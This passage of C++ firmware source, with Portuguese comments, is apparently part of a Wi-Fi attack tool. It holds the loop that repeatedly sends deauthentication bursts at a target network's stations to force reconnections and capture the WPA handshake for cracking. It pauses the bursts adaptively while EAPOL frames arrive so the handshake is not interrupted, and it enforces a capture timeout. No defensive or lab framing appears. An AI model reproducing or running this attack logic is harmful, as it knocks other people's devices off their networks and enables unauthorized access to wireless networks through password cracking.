    // Dispara deauth de tempos em tempos para as estações do alvo caírem e reconectarem (o handshake passa no monitor).
    // Mas se acabou de chegar EAPOL, um handshake está em curso: segura a rajada p/ não cortar o M2 (deauth adaptativo).
    if (usarDeauth && millis() - ultimoDeauth >= CRACK_DEAUTH_INTERVALO_MS) {
      uint32_t ue = ultimoEapol.load(std::memory_order_relaxed);
      if (ue == 0 || millis() - ue >= CRACK_DEAUTH_PAUSA_MS) {
        ultimoDeauth = millis();
        mandarDeauthRajada();
      }
    }
    if ((millis() - capturaDesde) / 1000 >= CRACK_CAPTURA_MAX_S) return resultado();
    if (millis() - ultimoProgresso > 1000) { ultimoProgresso = millis(); progresso(); }
  }
}
